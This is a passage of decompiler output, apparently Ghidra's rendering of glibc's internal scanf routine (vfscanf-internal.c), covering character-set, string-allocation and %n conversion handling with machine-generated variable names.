                  local_6a0 = (long *)0x0;
                  pppppppuVar41 = local_668;
                  ppcVar43 = local_660;
                  iVar12 = local_68c + 1;
                  goto switchD_00423364_default;
                }
                lVar40 = *local_6a0;
                pppppppuVar39 = (uint *******)((long)local_6e8 + 1);
              }
              *local_6a0 = lVar40;
              pppppppuVar41 = (uint *******)(lVar40 + (long)local_6e8);
              pppppppuVar31 = local_650;
              local_6e8 = pppppppuVar39;
            }
          }
        }
        if ((-1 < (int)uVar15) && (uVar38 = (int)uVar15 - 1, uVar15 = (ulong)uVar38, uVar38 == 0)) {
          local_650 = (uint *******)CONCAT44(local_650._4_4_,(int)uVar29);
          uVar15 = (ulong)local_670 & 0xffffffff;
          pppppppuVar39 = local_6b0;
          local_6d8 = pppppppuVar41;
          goto LAB_0042639d;
        }
        ppppppuVar17 = pppppppuVar31[1];
        if (ppppppuVar17 < pppppppuVar31[2]) {
          pppppppuVar31[1] = (uint ******)((long)ppppppuVar17 + 1);
          uVar29 = (ulong)*(byte *)ppppppuVar17;
        }
        else {
          *(undefined8 *)(puVar34 + -8) = 0x426369;
          uVar29 = FUN_00430d40();
          if ((int)uVar29 == -1) {
            local_650 = (uint *******)CONCAT44(local_650._4_4_,0xffffffff);
            uVar15 = (ulong)local_670 & 0xffffffff;
            local_6a4 = *(int *)(in_FS_OFFSET + -0x18);
            pppppppuVar39 = local_6b0;
            local_6d8 = pppppppuVar41;
            goto LAB_0042639d;
          }
        }
        pppppppuVar39 = local_6b0;
      } while (*(byte *)((long)local_468 + (long)(int)uVar29) != (byte)local_678);
      local_650 = (uint *******)CONCAT44(local_650._4_4_,(int)uVar29);
      *(undefined8 *)(puVar34 + -8) = 0x426a80;
      local_6d8 = pppppppuVar41;
      FUN_00431cd0(pppppppuVar31,uVar29 & 0xff);
      uVar15 = (ulong)local_670 & 0xffffffff;
LAB_0042639d:
      plVar21 = local_6a0;
      pppppppuVar41 = local_668;
      ppcVar43 = local_660;
      iVar12 = local_68c;
      if (pppppppuVar42 == pppppppuVar39) goto switchD_00423364_default;
      if ((uint)local_688 == 0) {
        *(byte *)local_6d8 = 0;
        pppppppuVar39 = (uint *******)((long)local_6d8 + 1);
        if (((local_690 & 0x2100) != 0) &&
           ((uint *******)((long)pppppppuVar39 - *local_6a0) != local_6e8)) {
          *(undefined8 *)(puVar34 + -8) = 0x4263e9;
          lVar40 = FUN_0043cd50();
          if (lVar40 != 0) {
            *plVar21 = lVar40;
          }
        }
        local_68c = local_68c + 1;
        uVar15 = 0;
        local_6a0 = (long *)0x0;
        local_6d8 = pppppppuVar39;
      }
      goto LAB_00422471;
    }
    if ((uint)local_650 == -1) {
      *(int *)(in_FS_OFFSET + -0x18) = local_6a4;
LAB_0042a2e0:
      pppppppuVar41 = local_668;
      ppcVar43 = local_660;
      iVar12 = local_68c;
      if (local_68c == 0) {
LAB_0042a2ed:
        local_68c = -1;
        pppppppuVar41 = local_668;
        ppcVar43 = local_660;
        iVar12 = local_68c;
      }
      goto switchD_00423364_default;
    }
    ppppppuVar17 = pppppppuVar31[1];
    if (ppppppuVar17 < pppppppuVar31[2]) {
      pppppppuVar31[1] = (uint ******)((long)ppppppuVar17 + 1);
      local_650 = (uint *******)CONCAT44(local_650._4_4_,(uint)*(byte *)ppppppuVar17);
    }
    else {
      *(undefined8 *)(puVar34 + -8) = 0x42a2bc;
      iVar12 = FUN_00430d40(pppppppuVar31);
      uVar15 = (ulong)local_670 & 0xffffffff;
      local_650 = (uint *******)CONCAT44(local_650._4_4_,iVar12);
      if (iVar12 == -1) goto LAB_0042a2e0;
    }
    ppcVar43 = local_660;
    pppppppuVar41 = local_668;
    local_718 = (uint *******)local_598;
    auVar7._8_8_ = 0;
    auVar7._0_8_ = plStack_590;
    _local_598 = auVar7 << 0x40;
    if ((byte)local_678 == *(byte *)((long)local_468 + (long)(int)(uint)local_650)) {
      *(undefined8 *)(puVar34 + -8) = 0x42a2a8;
      FUN_00431cd0(local_698,(ulong)local_650 & 0xff);
      iVar12 = local_68c;
      goto switchD_00423364_default;
    }
    pppppppuVar42 = (uint *******)((long)pppppppuVar39 + 1);
    if ((uint)local_688 == 0) {
      lVar40 = 0;
      local_670 = (uint *******)local_58;
      pppppppuVar30 = local_6e8;
      uVar11 = (uint)local_650;
      local_6b0 = pppppppuVar39;
      if ((local_690 & 0x2100) != 0) {
        do {
          local_58[0] = (byte)local_650;
          *(undefined8 *)(puVar34 + -8) = 0x42acf6;
          lVar26 = FUN_00455b80(local_6e0,local_670,1,local_718);
          if (lVar26 == -2) {
            lVar40 = lVar40 + 1;
            if (lVar40 == 0x10) {
LAB_00427877:
              *(undefined **)(puVar34 + -8) = &UNK_00427896;
              FUN_004200d0("cnt < MB_LEN_MAX","vfscanf-internal.c",0xb1a,"__vfscanf_internal");
            }
          }
          else {
            lVar40 = (long)pppppppuVar30 * 4;
            local_6e0 = (uint *******)((long)local_6e0 + 4);
            if (local_6e0 == (uint *******)(*local_6a0 + lVar40)) {
              *(undefined8 *)(puVar34 + -8) = 0x42ad1c;
              lVar26 = FUN_0043cd50();
              if (lVar26 == 0) {
                *(undefined8 *)(puVar34 + -8) = 0x42ad78;
                lVar26 = FUN_0043cd50();
                plVar21 = local_6a0;
                if (lVar26 == 0) {
                  if ((local_690 & 0x2000) != 0) goto LAB_0042a2ed;
                  local_6a0 = (long *)0x0;
                  *(undefined4 *)(*plVar21 + -4 + (long)pppppppuVar30 * 4) = 0;
                  pppppppuVar41 = local_668;
                  ppcVar43 = local_660;
                  iVar12 = local_68c + 1;
                  goto switchD_00423364_default;
                }
                pppppppuVar30 = (uint *******)((long)pppppppuVar30 + 1);
                *local_6a0 = lVar26;
                local_6e0 = (uint *******)(lVar26 + lVar40);
              }
              else {
                pppppppuVar30 = (uint *******)((long)pppppppuVar30 * 2);
                *local_6a0 = lVar26;
                local_6e0 = (uint *******)(lVar26 + lVar40);
              }
            }
            if ((-1 < (int)uVar15) &&
               (uVar11 = (int)uVar15 - 1, uVar15 = (ulong)uVar11, (int)uVar11 < 1)) {
              pppppppuVar41 = local_668;
              ppcVar43 = local_660;
              local_6e8 = pppppppuVar30;
              iVar12 = local_68c;
              if (pppppppuVar42 != local_6b0) goto LAB_004282e8;
              goto switchD_00423364_default;
            }
            lVar40 = 0;
          }
          ppppppuVar17 = pppppppuVar31[1];
          if (ppppppuVar17 < pppppppuVar31[2]) {
            pppppppuVar31[1] = (uint ******)((long)ppppppuVar17 + 1);
            local_650 = (uint *******)CONCAT44(local_650._4_4_,(uint)*(byte *)ppppppuVar17);
          }
          else {
            *(undefined8 *)(puVar34 + -8) = 0x42adea;
            iVar12 = FUN_00430d40();
            local_650 = (uint *******)CONCAT44(local_650._4_4_,iVar12);
            if (iVar12 == -1) {
              local_6e8 = pppppppuVar30;
              if (lVar40 != 0) goto LAB_0042ae94;
              pppppppuVar41 = local_668;
              ppcVar43 = local_660;
              iVar12 = local_68c;
              if (pppppppuVar42 != local_6b0) goto LAB_0042ae12;
              goto switchD_00423364_default;
            }
          }
          pppppppuVar39 = local_6b0;
          if (*(byte *)((long)local_468 + (long)(int)(uint)local_650) == (byte)local_678)
          goto LAB_0042adac;
          pppppppuVar42 = (uint *******)((long)pppppppuVar42 + 1);
        } while( true );
      }
      while( true ) {
        local_58[0] = (undefined1)uVar11;
        *(undefined8 *)(puVar34 + -8) = 0x427863;
        lVar26 = FUN_00455b80(local_6e0,local_670,1,local_718);
        if (lVar26 == -2) {
          lVar40 = lVar40 + 1;
          if (lVar40 == 0x10) goto LAB_00427877;
        }
        else {
          if ((-1 < (int)uVar15) &&
             (uVar38 = (int)uVar15 - 1, uVar15 = (ulong)uVar38, (int)uVar38 < 1)) {
            local_650 = (uint *******)CONCAT44(local_650._4_4_,uVar11);
            pppppppuVar41 = local_668;
            ppcVar43 = local_660;
            iVar12 = local_68c;
            if (local_6b0 == pppppppuVar42) goto switchD_00423364_default;
            *(uint *)((long)local_6e0 + 4) = 0;
            pppppppuVar39 = local_6e0 + 1;
            goto LAB_0042832f;
          }
          lVar40 = 0;
          local_6e0 = (uint *******)((long)local_6e0 + 4);
        }
        ppppppuVar17 = pppppppuVar31[1];
        if (ppppppuVar17 < pppppppuVar31[2]) {
          pppppppuVar31[1] = (uint ******)((long)ppppppuVar17 + 1);
          uVar11 = (uint)*(byte *)ppppppuVar17;
        }
        else {
          *(undefined8 *)(puVar34 + -8) = 0x42afa4;
          uVar11 = FUN_00430d40();
          if (uVar11 == 0xffffffff) {
            local_650 = (uint *******)CONCAT44(local_650._4_4_,0xffffffff);
            if (lVar40 != 0) goto LAB_0042ae94;
            pppppppuVar41 = local_668;
            ppcVar43 = local_660;
            iVar12 = local_68c;
            if (local_6b0 != pppppppuVar42) goto LAB_0042ae12;
            goto switchD_00423364_default;
          }
        }
        if ((byte)local_678 == *(byte *)((long)local_468 + (long)(int)uVar11)) break;
        pppppppuVar42 = (uint *******)((long)pppppppuVar42 + 1);
      }
      local_650 = (uint *******)CONCAT44(local_650._4_4_,uVar11);
      pppppppuVar39 = local_6b0;
      pppppppuVar30 = local_6e8;
    }
    else {
      uVar29 = (ulong)local_650 & 0xffffffff;
      iVar12 = (int)uVar15;
      pppppppuVar41 = local_468;
      while( true ) {
        iVar13 = (int)uVar15;
        if ((-1 < iVar12) && (uVar11 = iVar13 - 1, uVar15 = (ulong)uVar11, uVar11 == 0)) {
          local_650._4_4_ = (undefined4)((ulong)local_650 >> 0x20);
          local_650 = (uint *******)CONCAT44(local_650._4_4_,(int)uVar29);
          pppppppuVar41 = local_668;
          ppcVar43 = local_660;
          iVar12 = local_68c;
          pppppppuVar30 = local_658;
          if (pppppppuVar39 == pppppppuVar42) goto switchD_00423364_default;
          goto LAB_0042246e;
        }
        ppppppuVar17 = pppppppuVar31[1];
        if (ppppppuVar17 < pppppppuVar31[2]) {
          pppppppuVar31[1] = (uint ******)((long)ppppppuVar17 + 1);
          uVar29 = (ulong)*(byte *)ppppppuVar17;
        }
        else {
          *(undefined8 *)(puVar34 + -8) = 0x427793;
          uVar29 = FUN_00430d40();
          pppppppuVar41 = local_468;
          if ((int)uVar29 == -1) {
            goto joined_r0x0042af45;
          }
        }
        uVar11 = (uint)uVar29;
        if ((byte)local_678 == *(byte *)((long)pppppppuVar41 + (long)(int)uVar11))
        goto LAB_0042af10;
        pppppppuVar42 = (uint *******)((long)pppppppuVar42 + 1);
        if (iVar13 < 0) break;
        iVar12 = (int)uVar15;
      }
LAB_00425bd4:
      ppppppuVar17 = pppppppuVar31[1];
      if (pppppppuVar31[2] <= ppppppuVar17) {
        *(undefined8 *)(puVar34 + -8) = 0x425be6;
        uVar11 = FUN_00430d40();
        pppppppuVar41 = local_468;
        if (uVar11 != 0xffffffff) goto LAB_00425bbc;
joined_r0x0042af45:
        local_650 = (uint *******)CONCAT44(local_650._4_4_,0xffffffff);
        pppppppuVar41 = local_668;
        ppcVar43 = local_660;
        iVar12 = local_68c;
        if (pppppppuVar39 != pppppppuVar42) {
          local_6a4 = *(int *)(in_FS_OFFSET + -0x18);
          pppppppuVar30 = local_658;
          goto LAB_0042246e;
        }
        goto switchD_00423364_default;
      }
      pppppppuVar31[1] = (uint ******)((long)ppppppuVar17 + 1);
      uVar11 = (uint)*(byte *)ppppppuVar17;
LAB_00425bbc:
      if ((byte)local_678 != *(byte *)((long)pppppppuVar41 + (long)(int)uVar11))
      goto code_r0x00425bd0;
LAB_0042af10:
      local_650 = (uint *******)CONCAT44(local_650._4_4_,uVar11);
      lVar40 = 0;
      pppppppuVar30 = local_6e8;
    }
LAB_0042adac:
    local_6e8 = pppppppuVar30;
    *(undefined8 *)(puVar34 + -8) = 0x42adbb;
    FUN_00431cd0();
    if (lVar40 != 0) {
LAB_0042ae94:
      *(undefined4 *)(in_FS_OFFSET + -0x18) = 0x54;
      pppppppuVar41 = local_668;
      ppcVar43 = local_660;
      iVar12 = local_68c;
      goto switchD_00423364_default;
    }
    pppppppuVar41 = local_668;
    ppcVar43 = local_660;
    iVar12 = local_68c;
    if (pppppppuVar39 == pppppppuVar42) goto switchD_00423364_default;
    uVar11 = (uint)local_688;
    goto joined_r0x0042add7;
  case 0x3e:
    local_650 = (uint *******)CONCAT44(local_650._4_4_,0xffffffff);
switchD_00422a0f_caseD_20:
    if ((local_690 & 1) == 0) {
      if (uVar38 == 0xffffffff) {
        uVar38 = 1;
      }
      uVar11 = local_690 & 8;
      if (uVar11 == 0) {
        pppppppuVar41 = local_668;
        ppcVar43 = local_660;
        iVar12 = local_68c;
        if ((local_690 & 0x2100) == 0) {
          if (local_6a8 == 0) {
            if ((uint)local_600 < 0x30) {
              uVar15 = local_600 & 0xffffffff;
              local_600 = CONCAT44(local_600._4_4_,(uint)local_600 + 8);
              plVar21 = (long *)(uVar15 + local_5f0);
            }
            else {
              plVar21 = plStack_5f8;
              plStack_5f8 = plStack_5f8 + 1;
            }
            local_6d8 = (uint *******)*plVar21;
          }
          else {
            uVar15 = *(ulong *)*local_6f8;
            local_588._0_8_ = *(long *)local_6f8[1];
            local_598._0_4_ = (undefined4)uVar15;
            uVar10 = local_598._0_4_;
            iVar13 = local_6a8 - 1;
            _local_598 = *local_6f8;
            if (iVar13 != 0) {
              uVar29 = uVar15 & 0xffffffff;
              bVar45 = false;
              do {
                uVar35 = (uint)uVar29;
                if (0x2f < uVar35) {
                  plStack_590 = (long *)(*(long *)(*local_6f8 + 8) + 8);
                  if (iVar13 != 1) {
                    plStack_590 = (long *)((long)plStack_590 + (ulong)(iVar13 - 1) * 8);
                  }
                  local_598 = (undefined1  [8])uVar15;
                  if (!bVar45) goto LAB_004295b6;
                  break;
                }
                uVar29 = (ulong)(uVar35 + 8);
                bVar45 = true;
                iVar13 = iVar13 + -1;
                uVar35 = uVar35 + 8;
              } while (iVar13 != 0);
              uVar10 = uVar35;
              local_598._0_4_ = uVar10;
            }
LAB_004295b6:
            if (uVar10 < 0x30) {
              plVar21 = (long *)((ulong)uVar10 + *(long *)local_6f8[1]);
              local_598._0_4_ = uVar10 + 8;
            }
            else {
              plVar21 = plStack_590;
              plStack_590 = plStack_590 + 1;
            }
            local_6d8 = (uint *******)*plVar21;
          }
          if (local_6d8 == (uint *******)0x0) goto switchD_00423364_default;
        }
        else {
          if (local_6a8 == 0) {
            if ((uint)local_600 < 0x30) {
              uVar15 = local_600 & 0xffffffff;
              local_600 = CONCAT44(local_600._4_4_,(uint)local_600 + 8);
              plVar21 = (long *)(uVar15 + local_5f0);
            }
            else {
              plVar21 = plStack_5f8;
              plStack_5f8 = plStack_5f8 + 1;
            }
            plVar21 = (long *)*plVar21;
          }
          else {
            uVar15 = *(ulong *)*local_6f8;
            local_588._0_8_ = *(long *)local_6f8[1];
            local_598._0_4_ = (undefined4)uVar15;
            uVar11 = local_598._0_4_;
            iVar13 = local_6a8 - 1;
            _local_598 = *local_6f8;
            if (iVar13 != 0) {
              uVar29 = uVar15 & 0xffffffff;
              bVar45 = false;
              do {
                uVar10 = (uint)uVar29;
                if (0x2f < uVar10) {
                  plStack_590 = (long *)(*(long *)(*local_6f8 + 8) + 8);
                  if (iVar13 != 1) {
                    plStack_590 = (long *)((long)plStack_590 + (ulong)(iVar13 - 1) * 8);
                  }
                  local_598 = (undefined1  [8])uVar15;
                  if (!bVar45) goto LAB_0042aade;
                  break;
                }
                uVar29 = (ulong)(uVar10 + 8);
                bVar45 = true;
                iVar13 = iVar13 + -1;
                uVar10 = uVar10 + 8;
              } while (iVar13 != 0);
              uVar11 = uVar10;
              local_598._0_4_ = uVar11;
            }
LAB_0042aade:
            if (uVar11 < 0x30) {
              plVar21 = (long *)((ulong)uVar11 + *(long *)local_6f8[1]);
              local_598._0_4_ = uVar11 + 8;
            }
            else {
              plVar21 = plStack_590;
              plStack_590 = plStack_590 + 1;
            }
            plVar21 = (long *)*plVar21;
          }
          local_6a0 = plVar21;
          if (plVar21 == (long *)0x0) goto switchD_00423364_default;
          local_670 = (uint *******)CONCAT44(local_670._4_4_,uVar38);
          local_678 = (uint *******)(CONCAT44(local_678._4_4_,local_690) & 0xffffffff00000008);
          uVar10 = 0x400;
          if ((int)uVar38 < 0x401) {
            uVar10 = uVar38;
          }
          *(undefined8 *)(puVar34 + -8) = 0x423d75;
          local_6d8 = (uint *******)FUN_0043c4b0((uint *******)(long)(int)uVar10);
          *plVar21 = (long)local_6d8;
          if (local_6d8 == (uint *******)0x0) {
            pppppppuVar41 = local_668;
            ppcVar43 = local_660;
            iVar12 = -1;
            if ((local_690 & 0x2000) == 0) {
              iVar12 = local_68c;
            }
            goto switchD_00423364_default;
          }
          if (local_700 == (ulong *)0x0) {
LAB_004271be:
            puVar27 = puVar34 + -0x120;
            *(undefined8 *)(puVar34 + -8) = *(undefined8 *)(puVar34 + -8);
            puVar22 = (ulong *)((ulong)(puVar34 + -0x111) & 0xfffffffffffffff0);
            *puVar22 = 0;
            uVar15 = 1;
            puVar22[1] = (ulong)local_700;
            uVar29 = 0;
            local_700 = puVar22;
          }
          else {
            uVar29 = *local_700;
            uVar15 = uVar29 + 1;
            puVar27 = puVar34;
            if (uVar29 == 0x20) goto LAB_004271be;
          }
          *local_700 = uVar15;
          local_700[uVar29 + 2] = (ulong)local_6a0;
          puVar34 = puVar27;
          uVar11 = (uint)local_678;
          local_6e8 = (uint *******)(long)(int)uVar10;
          uVar38 = (uint)local_670;
        }
      }
      if ((uint)local_650 == -1) {
        *(int *)(in_FS_OFFSET + -0x18) = local_6a4;
LAB_00423e87:
        pppppppuVar41 = local_668;
        ppcVar43 = local_660;
        iVar12 = local_68c;
        if (local_68c == 0) {
LAB_00423e95:
          local_68c = -1;
          pppppppuVar41 = local_668;
          ppcVar43 = local_660;
          iVar12 = local_68c;
        }
        goto switchD_00423364_default;
      }
      ppppppuVar17 = pppppppuVar31[1];
      if (ppppppuVar17 < pppppppuVar31[2]) {
        pppppppuVar31[1] = (uint ******)((long)ppppppuVar17 + 1);
        local_650 = (uint *******)CONCAT44(local_650._4_4_,(uint)*(byte *)ppppppuVar17);
      }
      else {
        local_678 = (uint *******)CONCAT44(local_678._4_4_,uVar11);
        local_670 = (uint *******)CONCAT44(local_670._4_4_,uVar38);
        *(undefined8 *)(puVar34 + -8) = 0x42847e;
        iVar12 = FUN_00430d40();
        local_650 = (uint *******)CONCAT44(local_650._4_4_,iVar12);
        uVar11 = (uint)local_678;
        uVar38 = (uint)local_670;
        if (iVar12 == -1) goto LAB_00423e87;
      }
      pppppppuVar42 = (uint *******)((long)pppppppuVar39 + 1);
      if (uVar11 != 0) {
        uVar38 = uVar38 - 1;
        uVar15 = (ulong)uVar38;
        if (uVar38 != 0) {
          do {
            ppppppuVar17 = pppppppuVar31[1];
            if (ppppppuVar17 < pppppppuVar31[2]) {
              pppppppuVar31[1] = (uint ******)((long)ppppppuVar17 + 1);
              uVar11 = (uint)*(byte *)ppppppuVar17;
            }
            else {
              *(undefined8 *)(puVar34 + -8) = 0x42696d;
              uVar11 = FUN_00430d40();
              if (uVar11 == 0xffffffff) goto LAB_00423e87;
            }
            pppppppuVar42 = (uint *******)((long)pppppppuVar42 + 1);
            uVar38 = uVar38 - 1;
          } while (uVar38 != 0);
          local_650 = (uint *******)CONCAT44(local_650._4_4_,uVar11);
          uVar15 = 0;
        }
        goto LAB_00422471;
      }
      if ((local_690 & 0x2100) == 0) {
        uVar29 = (ulong)local_650 & 0xffffffff;
        uVar15 = 0;
        pppppppuVar39 = local_6d8;
        while( true ) {
          pppppppuVar41 = (uint *******)((long)pppppppuVar39 + 1);
          *(byte *)pppppppuVar39 = (byte)uVar29;
          uVar38 = uVar38 - 1;
          if (uVar38 == 0) break;
          ppppppuVar17 = pppppppuVar31[1];
          pppppppuVar39 = pppppppuVar41;
          if (ppppppuVar17 < pppppppuVar31[2]) {
            pppppppuVar31[1] = (uint ******)((long)ppppppuVar17 + 1);
            uVar29 = (ulong)*(byte *)ppppppuVar17;
          }
          else {
            *(undefined8 *)(puVar34 + -8) = 0x423e72;
            uVar11 = FUN_00430d40();
            uVar29 = (ulong)uVar11;
            if (uVar11 == 0xffffffff) goto LAB_00423e87;
          }
        }
        local_650 = (uint *******)CONCAT44(local_650._4_4_,(int)uVar29);
        pppppppuVar42 =
             (uint *******)(((long)pppppppuVar42 - (long)local_6d8) + (long)pppppppuVar39);
        local_6d8 = pppppppuVar41;
      }
      else {
        local_678 = (uint *******)((ulong)local_678 & 0xffffffff00000000);
        pppppppuVar39 = (uint *******)(long)(int)uVar38;
        pppppppuVar41 = local_6e8;
        while( true ) {
          local_670 = pppppppuVar41;
          if (local_6d8 == (uint *******)(*local_6a0 + (long)pppppppuVar41)) {
            local_688 = pppppppuVar41;
            if ((long)pppppppuVar39 <= (long)pppppppuVar41) {
              local_688 = pppppppuVar39;
            }
            local_688 = (uint *******)((long)local_688 + (long)pppppppuVar41);
            *(undefined8 *)(puVar34 + -8) = 0x428131;
            lVar40 = FUN_0043cd50();
            if (lVar40 == 0) {
              pppppppuVar41 = (uint *******)((long)pppppppuVar41 + 1);
              lVar40 = *local_6a0;
              *(undefined8 *)(puVar34 + -8) = 0x4283e9;
              lVar40 = FUN_0043cd50(lVar40);
              if (lVar40 == 0) goto LAB_00423e95;
              *local_6a0 = lVar40;
              local_6d8 = (uint *******)(lVar40 + (long)local_670);
            }
            else {
              *local_6a0 = lVar40;
              local_6d8 = (uint *******)(lVar40 + (long)pppppppuVar41);
              pppppppuVar41 = local_688;
            }
          }
          pppppppuVar30 = (uint *******)((long)local_6d8 + 1);
          *(byte *)local_6d8 = (byte)local_650;
          local_6d8 = pppppppuVar30;
          if ((int)pppppppuVar39 + -1 < 1) break;
          ppppppuVar17 = pppppppuVar31[1];
          if (ppppppuVar17 < pppppppuVar31[2]) {
            pppppppuVar31[1] = (uint ******)((long)ppppppuVar17 + 1);
            local_650 = (uint *******)CONCAT44(local_650._4_4_,(uint)*(byte *)ppppppuVar17);
          }
          else {
            *(undefined8 *)(puVar34 + -8) = 0x4281c2;
            iVar12 = FUN_00430d40(pppppppuVar31);
            local_650 = (uint *******)CONCAT44(local_650._4_4_,iVar12);
            if (iVar12 == -1) goto LAB_00423e87;
          }
          pppppppuVar39 = (uint *******)((long)pppppppuVar39 + -1);
        }
        uVar15 = (ulong)local_678 & 0xffffffff;
        pppppppuVar42 =
             (uint *******)
             ((byte *)((long)(int)uVar38 + (long)pppppppuVar42) + -(long)pppppppuVar39);
        local_6e8 = pppppppuVar41;
        if (((local_690 & 0x2100) != 0) &&
           (uVar14 = (uint)local_678,
           (uint *******)((long)pppppppuVar30 - *local_6a0) != pppppppuVar41)) goto LAB_00428196;
      }
LAB_00427178:
      local_68c = local_68c + 1;
      local_6a0 = (long *)0x0;
      goto LAB_00422471;
    }
switchD_00422a0f_caseD_0:
    if (uVar38 == 0xffffffff) {
      uVar38 = 1;
    }
    if ((local_690 & 8) == 0) goto LAB_00422fa8;
    uVar15 = 8;
LAB_0042307f:
    if ((uint)local_650 != -1) goto LAB_0042308c;
    break;
  case 0x49:
    local_650 = (uint *******)CONCAT44(local_650._4_4_,0xffffffff);
switchD_00422a0f_caseD_2b:
    pppppppuVar42 = pppppppuVar39;
    pppppppuVar30 = local_658;
    if ((local_690 & 8) == 0) {
      uVar15 = (ulong)(local_690 & 1);
      if ((local_690 & 1) == 0) {
        if ((local_690 & 4) == 0) {
          uVar15 = (ulong)(local_690 & 0x200);
          if ((local_690 & 0x200) == 0) {
            if (local_6a8 == 0) {
              if ((uint)local_600 < 0x30) {
                uVar29 = local_600 & 0xffffffff;
                local_600 = CONCAT44(local_600._4_4_,(uint)local_600 + 8);
                plVar21 = (long *)(uVar29 + local_5f0);
              }
              else {
                plVar21 = plStack_5f8;
                plStack_5f8 = plStack_5f8 + 1;
              }
              puVar23 = (undefined4 *)*plVar21;
            }
            else {
              uVar29 = *(ulong *)*local_6f8;
              local_588._0_8_ = *(long *)local_6f8[1];
              local_598._0_4_ = (undefined4)uVar29;
              uVar11 = local_598._0_4_;
              iVar12 = local_6a8 - 1;
              _local_598 = *local_6f8;
              if (iVar12 != 0) {
                uVar19 = uVar29 & 0xffffffff;
                bVar45 = false;
                do {
                  uVar38 = (uint)uVar19;
                  if (0x2f < uVar38) {
                    plStack_590 = (long *)(*(long *)(*local_6f8 + 8) + 8);
                    if (iVar12 != 1) {
                      plStack_590 = (long *)((long)plStack_590 + (ulong)(iVar12 - 1) * 8);
                    }
                    local_598 = (undefined1  [8])uVar29;
                    if (!bVar45) goto LAB_00428b01;
                    break;
                  }
                  uVar19 = (ulong)(uVar38 + 8);
                  bVar45 = true;
                  iVar12 = iVar12 + -1;
                  uVar38 = uVar38 + 8;
                } while (iVar12 != 0);
                uVar11 = uVar38;
                local_598._0_4_ = uVar11;
              }
LAB_00428b01:
              if (uVar11 < 0x30) {
                plVar21 = (long *)((ulong)uVar11 + *(long *)local_6f8[1]);
                local_598._0_4_ = uVar11 + 8;
              }
              else {
                plVar21 = plStack_590;
                plStack_590 = plStack_590 + 1;
              }
              puVar23 = (undefined4 *)*plVar21;
            }
            *puVar23 = (int)pppppppuVar42;
          }
          else {
            if (local_6a8 == 0) {
              if ((uint)local_600 < 0x30) {
                uVar15 = local_600 & 0xffffffff;
                local_600 = CONCAT44(local_600._4_4_,(uint)local_600 + 8);
                plVar21 = (long *)(uVar15 + local_5f0);
              }
              else {
                plVar21 = plStack_5f8;
                plStack_5f8 = plStack_5f8 + 1;
              }
              puVar27 = (undefined1 *)*plVar21;
            }
            else {
              uVar15 = *(ulong *)*local_6f8;
              local_588._0_8_ = *(long *)local_6f8[1];
              local_598._0_4_ = (undefined4)uVar15;
              uVar11 = local_598._0_4_;
              iVar12 = local_6a8 - 1;
              _local_598 = *local_6f8;
              if (iVar12 != 0) {
                uVar29 = uVar15 & 0xffffffff;
                bVar45 = false;
                do {
                  uVar38 = (uint)uVar29;
                  if (0x2f < uVar38) {
                    plStack_590 = (long *)(*(long *)(*local_6f8 + 8) + 8);
                    if (iVar12 != 1) {
                      plStack_590 = (long *)((long)plStack_590 + (ulong)(iVar12 - 1) * 8);
                    }
                    local_598 = (undefined1  [8])uVar15;
                    if (!bVar45) goto LAB_0042880b;
                    break;
                  }
                  uVar29 = (ulong)(uVar38 + 8);
                  bVar45 = true;
                  iVar12 = iVar12 + -1;
                  uVar38 = uVar38 + 8;
                } while (iVar12 != 0);
                uVar11 = uVar38;
                local_598._0_4_ = uVar11;
              }
LAB_0042880b:
              if (uVar11 < 0x30) {
                plVar21 = (long *)((ulong)uVar11 + *(long *)local_6f8[1]);
                local_598._0_4_ = uVar11 + 8;
              }
              else {
                plVar21 = plStack_590;
                plStack_590 = plStack_590 + 1;
              }
              puVar27 = (undefined1 *)*plVar21;
            }
            *puVar27 = (char)pppppppuVar42;
            uVar15 = 0;
          }
        }
        else {
          if (local_6a8 == 0) {
            if ((uint)local_600 < 0x30) {
              uVar29 = local_600 & 0xffffffff;
              local_600 = CONCAT44(local_600._4_4_,(uint)local_600 + 8);
              plVar21 = (long *)(uVar29 + local_5f0);
            }
            else {
              plVar21 = plStack_5f8;
              plStack_5f8 = plStack_5f8 + 1;
            }
            puVar20 = (undefined2 *)*plVar21;
          }
          else {
            uVar29 = *(ulong *)*local_6f8;
            local_588._0_8_ = *(long *)local_6f8[1];
            local_598._0_4_ = (undefined4)uVar29;
            uVar11 = local_598._0_4_;
            iVar12 = local_6a8 - 1;
            _local_598 = *local_6f8;
            if (iVar12 != 0) {
              uVar19 = uVar29 & 0xffffffff;
              bVar45 = false;
              do {
                uVar38 = (uint)uVar19;
                if (0x2f < uVar38) {
                  plStack_590 = (long *)(*(long *)(*local_6f8 + 8) + 8);
                  if (iVar12 != 1) {
                    plStack_590 = (long *)((long)plStack_590 + (ulong)(iVar12 - 1) * 8);
                  }
                  local_598 = (undefined1  [8])uVar29;
                  if (!bVar45) goto LAB_00429275;
                  break;
                }
                uVar19 = (ulong)(uVar38 + 8);
                bVar45 = true;
                iVar12 = iVar12 + -1;
                uVar38 = uVar38 + 8;
              } while (iVar12 != 0);
              uVar11 = uVar38;
              local_598._0_4_ = uVar11;
            }
LAB_00429275:
            if (uVar11 < 0x30) {
              plVar21 = (long *)((ulong)uVar11 + *(long *)local_6f8[1]);
              local_598._0_4_ = uVar11 + 8;
            }
            else {
              plVar21 = plStack_590;
              plStack_590 = plStack_590 + 1;
            }
            puVar20 = (undefined2 *)*plVar21;
          }
          *puVar20 = (short)pppppppuVar42;
        }
        goto LAB_00422471;
      }
      if (local_6a8 == 0) {
        if ((uint)local_600 < 0x30) {
          uVar15 = local_600 & 0xffffffff;
          local_600 = CONCAT44(local_600._4_4_,(uint)local_600 + 8);
          plVar21 = (long *)(uVar15 + local_5f0);
        }
        else {
          plVar21 = plStack_5f8;
          plStack_5f8 = plStack_5f8 + 1;
        }
      }
      else {
        _local_598 = *local_6f8;
        local_588._0_8_ = *(long *)local_6f8[1];
        iVar12 = local_6a8 - 1;
        uVar11 = (uint)*(undefined8 *)*local_6f8;
        if (iVar12 != 0) {
          bVar45 = false;
          uVar38 = uVar11;
          do {
            if (0x2f < uVar38) {
              plStack_590 = (long *)(*(long *)(*local_6f8 + 8) + 8);
              if (iVar12 != 1) {
                plStack_590 = (long *)((long)plStack_590 + (ulong)(iVar12 - 1) * 8);
              }
              local_598 = (undefined1  [8])*(undefined8 *)*local_6f8;
              if (!bVar45) goto LAB_00426ffc;
              local_598._0_4_ = uVar38;
              goto LAB_004272e9;
            }
            uVar38 = uVar38 + 8;
            bVar45 = true;
            iVar12 = iVar12 + -1;
          } while (iVar12 != 0);
          local_598._0_4_ = uVar38;
          uVar11 = uVar38;
        }
LAB_00426ffc:
        if (uVar11 < 0x30) {
